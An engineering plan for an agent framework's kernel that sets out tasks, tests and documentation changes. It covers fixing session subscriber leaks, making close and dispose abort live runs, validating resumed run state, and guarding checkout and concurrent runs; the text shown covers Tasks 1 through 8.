# Phase 21 Part C — kernel run path: session lifetime, run guards, a bounded approval preview, per-run cost, and a run scope

## Objectives

- Stop a session from keeping every subscriber it ever had (kernel-run K4). `EventSubscriber.close()` (`src/agent-session/event-subscriber.ts:118-121`) never calls `onClose`; only `return()` (`:81-85`) and an overflow (`:114-115`) do. `stream()`, `resume()` and every run-end close call `close()` (`src/agent-session/session.ts:793`, `:802`, `:974`, `:986`, `:1291-1293`), and a `for await` that ends because the iterator finished never calls `return()`, so each subscriber stays in `session.subscribers` (`:153`, `:702-703`) and is pushed every later event.
- Make `session.close()` and `agent.dispose()` end a live run before they report done (K6, K7), refuse new work on a closed handle, close sessions concurrently on dispose (P2), and give hosts `await using` for handles (K17).
- Stop a throw between claiming a run and its `try` from wedging the session (K5), and keep a resumed run's wall-time counter (K15).
- Refuse `checkout()` during a run (K9); stop a refused concurrent `run()` from emitting `run.failed` into the live run (K13); leave the session unchanged when `resume()` is refused (K14).
- Answer each call of a stopped parallel round with its own error, and answer a dispose abort per call on the parallel path as the serial path does (K12).
- Delete the in-memory `dispatched` mark that nothing reads (K16).
- Stop a throwing `tool.call` handler's error text from reaching the model (S2).
- Show the whole redacted call in the kernel's own `host.ui` confirm, or do not prompt (REPORT §2.2, the kernel instance of ext-orchestration S1).
- Make the per-run kernel cost stop growing with the branch (P1), then split the `RuntimeAgentSession` class, `assembleRoundContext` and `dispatchToolCallInScope` (C1, C2, C3) and remove the area's duplicates and dead code.

## Expected Outcome

- A session with 200 finished `stream()` calls and 100 finished `subscribe()` + `run()` pairs has `subscribers.size === 0`.
- `session.close()` during a run aborts the run with reason code `session_closed`, waits for it to settle (bounded by `limits.backgroundSettleMs`), and only then reports the session closed. `agent.dispose()` sees such a session and no tool executes after `dispose()` begins. `run`, `stream`, `resume`, `continue`, `continueStream`, `steer`, `compact` and `checkout` on a closing or closed handle throw `SessionClosedError` (`ERR_PRISM_SESSION_CLOSED`).
- `Session` is `AsyncDisposable`: `await using session = await agent.session()` closes it at scope end. `agent.inspect()` reports the number of open handles.
- A stored suspension with `deadlineAt: "not-a-date"` or a negative counter fails `resume()` with `AgentRunStateError` before any state changes, and the next `run()` on the same object works. A resumed run's `wallTimeMs` continues from the stored value.
- `checkout()` during a run throws; a refused concurrent `run()` throws without emitting; a refused `resume()` leaves loaded skills and other session state as they were.
- A throwing `tool.call` handler denies the call with `"<package>:tool.call failed"`; the error text reaches `hook.error` observers only.
- The kernel's `host.ui` confirm shows the redacted arguments as sorted, indented JSON up to `ceilings.askPreviewChars` (default 32,768). A call whose preview would be longer is not prompted: it suspends (or is denied under `approvals: "deny"`).
- On the probe fixture (one tool call per run, compaction off), per-run kernel time at 12,000 branch entries is within 3× the time at 400 entries (today 28.8 ms vs 2.2 ms, 13×).
- `session.ts` holds no per-run `active*` fields: a `RunScope` object is created at run start and dropped whole at run end.

This plan implements roadmap **Phase 21 Part C** (entry written by plan 253 Task 2; Phase 21 does not exist in `roadmap.md` until that task lands). **Released after 0.15.0; no version bump or publish.** It changes kernel contracts — when `close()` resolves and what a closed handle accepts, a new error class and abort code, `Session` as `AsyncDisposable`, a new ceiling, the `tool.call` throw reason, the concurrent-`run()` event rule, and a new `AgentInspection` field — so **Task 1 is the phase review**. Dependencies: plan **241** Task 9 (the `run_checkpoint` resume claim in `prepareResume`, one `allow_once` per replay) before Tasks 6 and 8; plan **243** Task 2 (the call-id set built in the history-repair pass) before Task 11, Task 4 (deletes `observingHookError`) and Task 5 (the size fallback in `dispatchToolCallInScope`) before Tasks 12 and 13; plan **247** Task 2 (`session.closed` fires when the last handle of an id closes) before Tasks 2–5, which build on that rule. Not in this plan: kernel-run K8 (abort-aware provider streams and hook time limits) and K11 (tool result cap) go to plan 276, K10 (trace id) to plan 269. The probes are in the git-ignored `code-reviews/2026-12-05-non-memory/probes/kernel-run/`; each task restates its scenario and turns the probe into a named test first.

Cost knobs: Task 4 makes `close()` and `dispose()` wait for a live run, up to `limits.backgroundSettleMs` per session (default unchanged); Task 10 adds `ceilings.askPreviewChars`. No new model calls or store writes.

## Tasks

- [ ] Task 1: Phase review (read-only)
  - Acceptance Criteria:
    - Functional: The task note records, citing `file:line` from the tree after plans 241, 243 and 247:
      - (a) **Subscribers.** Every `new EventSubscriber(` (`session.ts:702`, `create-agent.ts:316`), every `close()` / `return()` / `closeRunSubscribers()` / `closeSubscribers()` call, and whether any caller relies on a closed subscriber staying in the set (expected: none).
      - (b) **Close and dispose.** `close()`/`closeSession()` (`session.ts:929-952`) as plan 247 Task 2 left them; `dispose()` (`create-agent.ts:391-405`); `reload()`'s active-run check (`:337`, `:363`); every caller of `session.close()` in `src/`, `packages/hosts/`, `packages/extensions/` (delegate, workflows), `apps/prism-agent`; which of them close a handle while a run is live and expect it to continue (expected: none).
      - (c) **Methods on a closed handle.** For each `Session` member, what happens today after `close()` (a run, a resume, a steer, a fork, a read), and which ones Task 4 refuses. Whether any host or package calls a read (`entries`, `messages`, `fork`) on a closed handle (those stay allowed).
      - (d) **`AsyncDisposable`.** That `Symbol.asyncDispose` and the `AsyncDisposable` interface type-check under the root and package `tsconfig`s (`target: ES2022`, `types: ["node", …]`), and that Bun's version floor (1.4.4) runs `await using`.
      - (e) **Run start.** Every statement between `session.activeRun = controller` (`assemble.ts:829`) and the `try` (`:886`) that can throw; every writer and reader of the `active*` fields (`session.ts:157-283`, `assemble.ts:829-883`, `persist.ts:320-381`) — the inventory Task 12 moves into `RunScope`.
      - (f) **Resume.** `prepareResume` as plan 241 Task 9 left it: the order of the scope check, `restoreRunSessionState`, `resolveRunDecisions`, the fingerprint check and the claim; whether `resolveRunDecisions` reads anything `restoreRunSessionState` sets.
      - (g) **Durable mark.** Every reader of `PendingToolCall.status` and `pending.status` (today none outside `parseAgentRunState`, `src/agent-run-state.ts:299`) and of `serializeDurableMark` (`tool-round.ts:92`, `:567`); whether plan 241's claim makes the mark redundant.
      - (h) **History passes per run.** Where `repairUnansweredToolCalls` runs (run start, rebuild), where plan 243 builds its call-id set, and every per-turn walk of the whole branch (`content.ts:153-155`, `assemble.ts:81-85`, `input.ts:172`, `session-stores.ts:367-379`, `helpers.ts:164`).
      - (i) **Contracts touched**, each classified as *expressible with what exists* or *kernel addition* (kind, payload, error policy): `SessionClosedError` and the `session_closed` abort code; `Session extends AsyncDisposable`; `AgentCeilings.askPreviewChars`; `AgentInspection.sessions`; the `tool.call` throw reason; the concurrent-`run()` rule. Expected: all are changes to existing kernel types; no new hook, slot or primitive.
    - Performance: n/a — read-only.
    - Code Quality: Each finding that changes Tasks 2–14 is written as "Task N assumed X; the code does Y; Task N changes to Z".
    - Security: Records whether any consumer would let a closed handle keep running tools after `dispose()` (the property docs/agent.md:397-406 promises).
  - Approach:
    - Documentation Reviewed:
      - `code-reviews/2026-12-05-non-memory/areas/kernel-run.md` (K4–K7, K9, K12–K17, S2, P1, P2, C1–C3, simplification list); REPORT §2.2, §3.5, §4, §5
      - `docs/agent.md` (sessions, `close`, `dispose` at `:390-406`), `docs/events.md`, `docs/hooks.md:89`, `:118`, `docs/host.md` (`confirm`), `docs/limits.md`
      - Plans 241 Task 9, 243 Tasks 2/4/5, 247 Task 2
    - Options Considered:
      - Skip the review because each finding is local — rejected: Tasks 4, 5 and 10 change what hosts can rely on (close, dispose, the confirm), and Task 12 moves every per-run field; the inventory must exist first.
    - Chosen Approach:
      - Read, record, then confirm or re-cut Tasks 2–14.
    - API Notes and Examples:
      ```bash
      timeout 60 graft callers closeSession --depth all
      timeout 60 graft grep "new EventSubscriber("
      timeout 60 graft grep "activeRun"
      ```
    - Files to Create/Edit:
      - `plans/255-…md`: the task note only
    - References:
      - kernel-run K4, K5, K6, K7, K9, K12, K13, K14, K15, K16, K17, S2, P1, P2, C1, C2, C3; REPORT §2.2 (kernel approval preview); plans 241, 243, 247
  - Test Cases to Write:
    - none — read-only
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: no
    - Docs pages to create/edit:
      - none — the review changes no behavior
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

- [ ] Task 2: A closed subscriber leaves its session's subscriber set
  - Acceptance Criteria:
    - Functional:
      - `EventSubscriber.close()` calls `onClose` once (guarded by `closed`), so every path that closes a subscriber — `return()`, overflow, `stream()`/`resume()` finally blocks, `closeRunSubscribers()`, `closeSubscribers()` — removes it from its owner's set. `return()` calls `close()` only.
      - The same rule removes closed `agent.subscribe()` subscribers from the agent's set (`create-agent.ts:316-318`).
      - Scenario (probe `kernel-run/p2.ts`): a memory-store session; 200 `stream("x")` calls read to the end, then 100 rounds of `subscribe()` with a consumer that reads until done plus `run("y")`. Today `subscribers.size` is 200, then 300, and each later event is pushed to every one. After the fix it is 0 after each phase.
    - Performance: Per-event fan-out is O(live subscribers), not O(runs so far). No added cost.
    - Code Quality: The fix is in `EventSubscriber`; no caller adds its own `delete`.
    - Security: n/a — no trust boundary changes; a closed subscriber already received nothing.
  - Approach:
    - Documentation Reviewed:
      - `src/agent-session/event-subscriber.ts:53-121`; `src/agent-session/session.ts:697-705`, `:771-812`, `:960-996`, `:1288-1298`; `src/agent-session/create-agent.ts:315-319`, `:403-404`
      - Task 1 (a)
    - Options Considered:
      - Delete in `closeRunSubscribers`/`ownedStream` — rejected: four call sites, and `agent.subscribe()` would still leak through any path that calls `close()`.
      - Hold subscribers weakly — rejected: a live subscriber must not be collected while its consumer awaits `next()`.
    - Chosen Approach:
      - `close()` owns the removal.
    - API Notes and Examples:
      ```ts
      close(): void {
        if (this.closed) return;
        this.closed = true;
        for (const waiter of this.drainWaiters()) waiter.resolve({ value: undefined, done: true });
        this.onClose();
      }
      ```
    - Files to Create/Edit:
      - `src/agent-session/event-subscriber.ts`
      - `src/__tests__/event-subscriber.test.ts` (existing suite; new cases), `src/__tests__/session-subscribers-released.test.ts` (created)
      - `CHANGELOG.md`
    - References:
      - kernel-run K4; probe `kernel-run/p2.ts`; REPORT §3.5; plan 247 Task 2 (per-request handles are dropped whole, so K4 did not block HP-01)
  - Test Cases to Write:
    - `finished_streams_leave_no_subscribers` (probe p2, first half): fails today with size 200.
    - `subscribe_until_done_leaves_no_subscriber` (probe p2, second half).
    - `acrossRuns_subscriber_stays_until_closed`: an `acrossRuns` subscriber survives a run end and leaves the set on `close()`.
    - `agent_subscriber_close_releases_it`.
    - `overflowed_subscriber_is_removed_once`: overflow then `return()` calls `onClose` once.
    - Loop conformance passes from the default loop and a custom loop.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: no (memory release only)
    - Docs pages to create/edit:
      - `CHANGELOG.md`: `## [Unreleased]`, Fixed
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

- [ ] Task 3: A run never claims the session before it can fail, and a resumed run keeps its counters
  - Acceptance Criteria:
    - Functional:
      - **K5.** In `executeRun` (`assemble.ts`), every step that can throw before the `try` — `new RunLimitTracker(...)`, `session.runRedactor(...)`, `bridgeAbort(...)` — runs before `session.activeRun = controller`. The claim and the abort bridge are set up immediately before the `try`, so a throw leaves `hasActiveRun()` false and no abort listener attached.
      - `parseAgentRunState` (`src/agent-run-state.ts:270-289`) rejects, with `AgentRunStateError("Malformed agent run counters")` / `("Malformed agent run deadline")`: a `counters` object with a missing, non-finite, negative, or (except `cost`) non-integer member, and a `deadlineAt` that `Date.parse` cannot read. `prepareResume` and `continue()` therefore fail before any state changes.
      - Scenario (probe `kernel-run/p4.ts` case c): a session suspends on an ask; its stored `suspended_run` entry is copied with `deadlineAt: "not-a-date"` into a new store; `resume(allow)` on a fresh agent rejects. Today `hasActiveRun()` stays true and every later `run()` on that object fails "Agent session already has an active run". After the fix `resume()` rejects with `AgentRunStateError` and the next `run()` completes.
      - **K15.** `RunLimitTracker` (`src/run-limits.ts:378-470`) starts its wall clock at the restored `counters.wallTimeMs`, so `snapshot().wallTimeMs` of a resumed run is the stored value plus the time since resume (still capped at `maxWallTimeMs`). The stored `deadlineAt` keeps deciding the wall limit, as today.
    - Performance: No added work; validation is a pass over 12 counters.
    - Code Quality: No new error class; the tracker gains no option (it reads `snapshot.wallTimeMs`, which it already receives).
    - Security: A tampered or corrupt stored state fails closed before it can lock the session.
  - Approach:
    - Documentation Reviewed:
      - `src/agent-session/session/assemble.ts:812-886`; `src/agent-run-state.ts:266-330`; `src/run-limits.ts:366-470`; `src/agent-session/session.ts:819-866`, `:885-896`
      - `docs/agent.md` (resume), `docs/limits.md` (wall time)
    - Options Considered:
      - Move the claim inside the `try` — rejected: the `catch` would then emit `run.failed` and persist a run that never started.
      - Validate only in `RunLimitTracker` — rejected: the tracker runs after other session work; the stored state should fail at parse, where the other shape checks are.
    - Chosen Approach:
      - Build, then claim; validate at parse; continue the wall counter from the snapshot.
    - API Notes and Examples:
      ```ts
      const limits = new RunLimitTracker(resolvedLimits, { snapshot: resumed?.state?.counters, deadlineAt: resumed?.state?.deadlineAt, … });
      session.activeRun = controller; // only after everything that can throw
      ```
    - Files to Create/Edit:
      - `src/agent-session/session/assemble.ts`, `src/agent-run-state.ts`, `src/run-limits.ts`
      - `src/__tests__/run-start-claim.test.ts` (created); `src/__tests__/run-limits.test.ts`, `src/__tests__/agent-run-state.test.ts` (existing suites; new cases)
      - `docs/agent.md` (resume: what a malformed stored state does), `CHANGELOG.md`
    - References:
      - kernel-run K5, kernel-run K15; probe `kernel-run/p4.ts` (case c); REPORT §5 (`AgentSession` row: K5)
  - Test Cases to Write:
    - `malformed_deadline_does_not_wedge_the_session` (probe p4 c): fails today (`hasActiveRun()` true, next run refused).
    - `negative_counter_is_rejected_at_parse`.
    - `tracker_throw_leaves_no_active_run_or_listener`: a forced tracker throw; `hasActiveRun()` false and the caller's signal has no listener left.
    - `resumed_run_wall_counter_continues`: a run suspends after ~50 ms; the resumed run's `snapshot().wallTimeMs` starts at the stored value. Fails today (restarts at 0).
    - `stored_deadline_still_decides_the_wall_limit`.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: yes — a malformed stored state now fails `resume()`/`continue()`; the reported wall counter of a resumed run
    - Docs pages to create/edit:
      - `docs/agent.md`: resume section, one sentence on malformed stored state
      - `CHANGELOG.md`: `## [Unreleased]`, Fixed
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

- [ ] Task 4: `close()` ends the live run first, a closed handle refuses work, and `dispose()` closes sessions together
  - Acceptance Criteria:
    - Functional:
      - `RuntimeAgentSession` keeps the promise of its live run (set in `runInternal`, cleared when it settles).
      - `close()` on a session with a live run aborts it with reason `{ code: "session_closed" }`, then awaits the run, bounded by `limits.backgroundSettleMs`, before the rest of today's close (children, background settle, `session.closed` per plan 247's last-handle rule, subscribers). The session leaves the agent's `openSessions` only when its run has settled; if the bound expires first, `close()` resolves and the session is removed when the run settles.
      - The run ends `aborted` with `error.code: "session_closed"`, mapped in `executeRun`'s catch as `agent_disposed` is today (`assemble.ts:938-941`). A dispose abort still wins over a close abort.
      - From the moment `close()` starts, `run`, `stream`, `resume`, `continue`, `continueStream`, `steer`, `compact` and `checkout` throw `SessionClosedError` (`code: "ERR_PRISM_SESSION_CLOSED"`, exported beside `AgentDisposedError` in `src/contracts-core/agent.ts`). Reads (`entries`, `messages`, `leafId`, `contextMeter`, `limits`, `fork`) stay allowed, as Task 1 (c) confirms.
      - `agent.dispose()` closes open sessions with `Promise.allSettled` (`create-agent.ts:399`), not one after another.
      - Scenarios (probe `kernel-run/p3.ts`): (a) a run whose provider asks for one tool on each of three turns; `session.close()` 10 ms in, then `agent.dispose()`. Today `dispose()` resolves, then the run executes three tools and completes. After the fix no tool runs after `close()` begins and the run ends `aborted` / `session_closed`. (b) A run in a 500 ms tool with a store and ledger that each delay 15 ms; `agent.dispose()` at 120 ms. Today the log is `DISPOSE RESOLVED` → `append message:tool` → `ledger run:aborted`. After the fix both writes come before `DISPOSE RESOLVED`.
    - Performance: `close()` and `dispose()` wait up to `backgroundSettleMs` (default unchanged) per live run; sessions close concurrently, so dispose waits for the slowest, not the sum.
    - Code Quality: One error class, one abort code; no flag on `close()`.
    - Security: `docs/agent.md:397-406`'s promise holds: no tool executes after `dispose()` begins, including runs on handles the host closed first. A closed handle cannot start work the agent no longer tracks.
  - Approach:
    - Documentation Reviewed:
      - `src/agent-session/session.ts:904-952`; `src/agent-session/create-agent.ts:334-405`; `src/agent-session/session/assemble.ts:926-1004`; `src/loop/dispatch.ts:22-24`, `:53`
      - `docs/agent.md:390-406`, `:506`; `src/contracts-core/agent.ts:239-252`, `:280-288`
      - Task 1 (b), (c); plan 247 Task 2
    - Options Considered:
      - Keep the session registered while its run is live but do not abort — rejected: `close()` is the host saying it is done; a run nobody watches should not keep spending.
      - Await the run without a bound — rejected: a provider stream that ignores its signal (K8, plan 276) would hang `close()` and `dispose()` forever.
      - Let a closed handle run again (today's behavior) — rejected: that run is outside `openSessions`, so `dispose()` and `reload()` cannot see it.
    - Chosen Approach:
      - Abort, wait bounded, deregister on settle; refuse new work once closing.
    - API Notes and Examples:
      ```ts
      const run = session.run("go");
      await session.close();          // aborts; run settles as aborted/session_closed (bounded by backgroundSettleMs)
      await session.run("again");     // throws SessionClosedError (ERR_PRISM_SESSION_CLOSED)
      ```
    - Files to Create/Edit:
      - `src/agent-session/session.ts`, `src/agent-session/create-agent.ts`, `src/agent-session/session/assemble.ts`
      - `src/contracts-core/agent.ts` (`SessionClosedError`, `SESSION_CLOSED_CODE`), `src/index.ts` (export)
      - `src/__tests__/session-close-live-run.test.ts` (created); `src/__tests__/agent-dispose.test.ts` (existing; new cases)
      - `scripts/compat-baseline/arnilo__prism.txt` (additive; `bun scripts/release.mjs gate --update-baseline`, diff in the task note); `src/__tests__/public-export-contract.test.ts` (root-export freeze updated deliberately)
      - `packages/hosts/host-builder/data/api.json`, `errors.json` (regenerate with `bun scripts/host-builder-index.mjs`)
      - Callers Task 1 (b) finds that close a handle and then use it (expected none); every one is fixed in this task
      - `docs/agent.md` (`close()`, `dispose()`, a closed handle), `docs/events.md` (`run.failed` code `session_closed`), `CHANGELOG.md`
    - References:
      - kernel-run K6, kernel-run K7, kernel-run P2; probe `kernel-run/p3.ts` (a, b); REPORT §3.5
  - Test Cases to Write:
    - `close_mid_run_then_dispose_runs_no_more_tools` (probe p3 a): fails today (three tools after dispose).
    - `dispose_resolves_after_the_aborted_runs_writes` (probe p3 b): fails today (writes after `DISPOSE RESOLVED`).
    - `closed_handle_refuses_run_with_session_closed`: one case per refused member; fails today (runs).
    - `closed_handle_still_reads_entries`.
    - `close_bound_expires_and_session_leaves_registry_on_settle`: a tool that ignores its signal for 2× the bound; `close()` resolves at the bound and `openSessions` drops the session when the run settles.
    - `dispose_closes_sessions_concurrently`: three sessions each with 100 ms background settle; dispose takes about 100 ms, not 300.
    - `dispose_abort_wins_over_close_abort`.
    - Reference host suite (`bun run --filter @arnilo/prism-agent test`) passes.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: yes — `close()` semantics, a new error and abort code, dispose ordering
    - Docs pages to create/edit:
      - `docs/agent.md`: `close()` row and paragraph, `dispose()`, "A closed handle"
      - `docs/events.md`: `run.failed` codes
      - `CHANGELOG.md`: `## [Unreleased]`, Changed (behavior) and Fixed
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

- [ ] Task 5: `await using` for session handles, and an open-handle count in `inspect()`
  - Acceptance Criteria:
    - Functional:
      - `Session` extends `AsyncDisposable`; `[Symbol.asyncDispose]()` calls `close()`. `await using session = await agent.session()` closes the handle when the scope ends, including on a throw.
      - `agent.inspect()` gains `sessions: { open: number }`, the size of the agent's `openSessions` (handles, not distinct ids).
      - `docs/agent.md` states the lifetime rule: every handle stays in memory (history snapshot, package state) until `close()`; a host that opens a handle per request closes it in `finally` or with `await using`; idle eviction of long-lived handles is a host concern (the host kit's registry, plan 262), not a kernel timer.
      - The backlog entry "Close the agent's sessions on `agent.dispose()`" (`plans/backlog.md:386`) is marked delivered in the task note and in the backlog (plan 177 Task 5 added `openSessions` and the dispose close; `fork()` registers its session at `session.ts:1114-1115`).
    - Performance: n/a — one symbol method and one integer.
    - Code Quality: No kernel idle timer; no weak registry.
    - Security: n/a — no trust boundary changes.
  - Approach:
    - Documentation Reviewed:
      - `src/contracts-core/agent.ts` (`Session`, `Agent.inspect`), `src/agent/inspect.ts`, `src/agent-session/create-agent.ts:184-216`
      - Task 1 (d); plan 247 Tasks 3–4 (host registries); REPORT §3.5, §6.1 (host kit "session registry with idle TTL")
    - Options Considered:
      - Kernel idle eviction (`AgentConfig.sessions.idleCloseMs`) — rejected: the kernel cannot know a host still holds a handle, so it would close handles under live hosts; plan 247's last-handle rule makes eviction safe for package state but not for the host's reference. The host kit (plan 262) owns the TTL registry.
      - Weak references in `openSessions` with a `FinalizationRegistry` that fires `session.closed` — rejected: `dispose()` must reach every handle, and package cleanup on garbage collection is not deterministic.
    - Chosen Approach:
      - Make the right pattern one line (`await using`) and the leak visible (`inspect().sessions.open`).
    - API Notes and Examples:
      ```ts
      async function handle(request: Request) {
        await using session = await agent.session({ id: request.threadId });
        return session.run(await request.text());
      }
      agent.inspect().sessions.open; // 0 after every request
      ```
    - Files to Create/Edit:
      - `src/contracts-core/agent.ts`, `src/agent-session/session.ts`, `src/agent/inspect.ts`, `src/agent-session/create-agent.ts`
      - `src/__tests__/session-async-dispose.test.ts` (created); `src/__tests__/agent-inspect.test.ts` (existing; new case)
      - `scripts/compat-baseline/arnilo__prism.txt` (additive; regenerate, diff in the note)
      - `examples/` — the request-per-session example, if Task 1 finds one, uses `await using` (tentative)
      - `docs/agent.md`, `CHANGELOG.md`; `plans/backlog.md` (the one entry's status line)
    - References:
      - kernel-run K17; REPORT §3.5; backlog "Close the agent's sessions on `agent.dispose()`"
  - Test Cases to Write:
    - `await_using_closes_the_session`: after the block `inspect().sessions.open` is back to its start and `session.closed` fired.
    - `await_using_closes_on_throw`.
    - `inspect_counts_open_handles`: two handles of one id count 2; closing one leaves 1.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: yes — `Session` is `AsyncDisposable`; a new inspection field
    - Docs pages to create/edit:
      - `docs/agent.md`: session lifetime paragraph, `inspect()` fields
      - `CHANGELOG.md`: `## [Unreleased]`, Added
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

- [ ] Task 6: Refused operations change nothing: `checkout` during a run, a concurrent `run()`, a refused `resume()`
  - Acceptance Criteria:
    - Functional:
      - **K9.** `checkout()` (`session.ts:1060-1068`) throws `Error("Agent session already has an active run")` when a run is active, as `compact()` does (`:1040`), before it touches `currentLeafId`.
      - Scenario (probe `kernel-run/p5.ts` case g): first run answers; a second run calls a tool held on a gate; `checkout(<first user entry>)` 30 ms in. Today it is accepted and the branch ends `user, tool, assistant` (a tool result with no call before it). After the fix `checkout` throws and the branch is unchanged.
      - **K13.** A `run()` refused because the session has an active run (`assemble.ts:812-816`) throws without emitting `run.failed`, so the live run's run-scoped subscribers and ledger see no event under a foreign run id.
      - **K14.** `prepareResume` calls `restoreRunSessionState` (`session.ts:838`) only after every check that can refuse the resume (`resolveRunDecisions`, the missing-decision check, the fingerprint check, and plan 241's claim). A refused `resume()` leaves loaded skills and every other session field as they were.
    - Performance: n/a — reordering and one guard.
    - Code Quality: Each guard sits where the operation starts; no new error class (the existing active-run message, as `compact()`).
    - Security: A refused resume cannot change which skills the next run sees.
  - Approach:
    - Documentation Reviewed:
      - `src/agent-session/session.ts:819-866`, `:1039-1068`; `src/agent-session/session/assemble.ts:812-816`; `src/agent-run-restore.ts`
      - Task 1 (f); plan 241 Task 9
    - Options Considered:
      - Let `checkout` abort the live run — rejected: a branch change is a host action that should not silently end work.
      - Keep `run.failed` for the refused run but on a separate channel — rejected: no run started; the caller already gets the error.
    - Chosen Approach:
      - Refuse before mutating, and emit nothing for work that never started.
    - API Notes and Examples:
      ```ts
      const run = session.run("second");
      await assert.rejects(session.checkout(firstLeaf), /active run/);
      ```
    - Files to Create/Edit:
      - `src/agent-session/session.ts`, `src/agent-session/session/assemble.ts`
      - `src/__tests__/session-run-guards.test.ts` (created); tests that asserted a `run.failed` for the refused concurrent run (Task 1 names them) are updated in this task
      - `docs/agent.md` (`checkout` row), `docs/events.md` (a refused `run()` emits nothing), `CHANGELOG.md`
    - References:
      - kernel-run K9, kernel-run K13, kernel-run K14; probe `kernel-run/p5.ts` (case g)
  - Test Cases to Write:
    - `checkout_during_run_is_refused` (probe p5 g): fails today.
    - `refused_concurrent_run_emits_no_event`: a subscriber of the live run sees no `run.failed` with a new run id.
    - `refused_resume_leaves_loaded_skills`: a stored state that loaded skill `b`, a resume refused for a missing decision; `getLoadedSkillNames()` unchanged. Fails today.
    - `refused_resume_on_fingerprint_drift_leaves_state`.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: yes — `checkout` refuses during a run; no event for a refused run
    - Docs pages to create/edit:
      - `docs/agent.md`: `checkout` row
      - `docs/events.md`: `run.failed` is emitted only for a run that started
      - `CHANGELOG.md`: `## [Unreleased]`, Fixed
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

- [ ] Task 7: A stopped parallel round answers each call with its own outcome
  - Acceptance Criteria:
    - Functional:
      - In `dispatchToolCallsInOrder`'s parallel path (`src/loop/dispatch.ts:68-118`), each worker records its own call's error by index. A call that threw gets its own error in its synthetic result; a call that was claimed but never threw and has no result gets `tool_call_not_dispatched`; the first failure is still what the round rethrows.
      - A dispose abort (`agent_disposed`) does not throw out of a worker (today `:85`); each remaining call is answered as the serial path answers it (`:53`: the dispatch runs and the kernel's dispose denial answers it), so both paths give the same rows for the same abort.
      - Run-control errors (suspension, loop state) keep today's rule: no synthetic row for the call that raised one.
    - Performance: n/a — one map of errors per stopped round.
    - Code Quality: The serial and parallel paths share one `settleUnanswered`-style helper for the rows.
    - Security: n/a — transcript accuracy only.
  - Approach:
    - Documentation Reviewed:
      - `src/loop/dispatch.ts` (whole file); `src/tools.ts:666-720` (dispose denial)
      - Verified sound in the review: abort mid parallel round answers every call in order (probe `kernel-run/p6.ts` case i); that test stays green
    - Options Considered:
      - Keep the first failure's text for every call — rejected: the model is told a different call's error.
    - Chosen Approach:
      - Per-index errors; same dispose rule on both paths.
    - API Notes and Examples:
      ```ts
      const errors = new Map<number, unknown>(); // index → that call's own throw
      ```
    - Files to Create/Edit:
      - `src/loop/dispatch.ts`
      - `src/__tests__/tool-dispatch-parallel.test.ts` (existing or created; Task 1 names it)
      - `CHANGELOG.md`
    - References:
      - kernel-run K12; probe `kernel-run/p6.ts` (case i, the passing regression)
  - Test Cases to Write:
    - `second_thrown_call_reports_its_own_error`: two parallel calls throw `A` and `B`; the second row says `B`. Fails today (`A`).
    - `parallel_dispose_abort_answers_each_call`: rows match the serial path's rows for the same abort.
    - `abort_mid_parallel_round_answers_every_call_in_order` (existing p6 i case) stays green.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: yes — the error text in synthetic rows
    - Docs pages to create/edit:
      - `CHANGELOG.md`: `## [Unreleased]`, Fixed
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

- [ ] Task 8: Delete the in-memory `dispatched` mark
  - Acceptance Criteria:
    - Functional:
      - If Task 1 (g) confirms that no code reads `PendingToolCall.status` or `pending.status` except `parseAgentRunState`, the `beforeExecute` mark in `bindDispatchToolCall` (`tool-round.ts:566-591`) and `serializeDurableMark` (`:86-100`) are deleted. The mark only rewrote the run's private `createMemoryRunStateCell()` (`session.ts:855-858`), so after a crash nothing could read it; crash safety comes from plan 241's tip-checked `run_checkpoint` claim (an unsettled approved call is answered outcome-unknown by `continue()`) and, for tools with durable effects, the effect store.
      - `PendingToolCall.status` keeps `"ready" | "dispatched"` and `parseAgentRunState` keeps accepting both, so stored suspensions from 0.14.x and 0.15.x parse; no public type changes.
      - If Task 1 (g) finds a reader, the task instead persists the mark through the claim's `run_checkpoint` (one append per approved call) and states that cost in `docs/agent.md`.
    - Performance: One fewer serialized write per approved call on resume.
    - Code Quality: No machinery that only an in-memory cell reads.
    - Security: The crash-path guarantee is plan 241's, unchanged; a test pins it.
  - Approach:
    - Documentation Reviewed:
      - `src/agent-session/session/tool-round.ts:86-100`, `:555-600`; `src/agent-session/session/persist.ts:39-80`; `src/agent-run-state.ts:30-43`, `:290-302`; `src/agent-session/continue.ts`
      - `git grep -n '"dispatched"' -- src` (2026-12-05: only the type, the parse, the two writes, and the effect store's own status)
    - Options Considered:
      - Persist the mark always — rejected unless a reader exists: one store write per approved call to record a status nobody reads, and it still cannot tell "finished but not appended" from "dispatched".
    - Chosen Approach:
      - Delete; keep the stored type readable.
    - API Notes and Examples:
      ```ts
      // tool-round.ts: dispatchToolCall(..., { /* no beforeExecute mark */ })
      ```
    - Files to Create/Edit:
      - `src/agent-session/session/tool-round.ts`
      - `src/__tests__/resume-once.test.ts` (plan 241's suite; the crash case stays green), `src/__tests__/session-resume.test.ts`
      - `CHANGELOG.md` (internal; one line under Changed only if a test-visible behavior moved)
    - References:
      - kernel-run K16; kernel-run simplification list (`serializeDurableMark`); plan 241 Task 9
  - Test Cases to Write:
    - `stored_state_with_dispatched_status_still_parses`.
    - `crash_after_claim_continues_not_resumes` (plan 241) stays green.
    - `parallel_approved_calls_still_execute_once_each` (the case `serializeDurableMark` was written for) stays green without it.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: no
    - Docs pages to create/edit:
      - none — internal removal; `docs/agent.md` only in the persist branch above
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

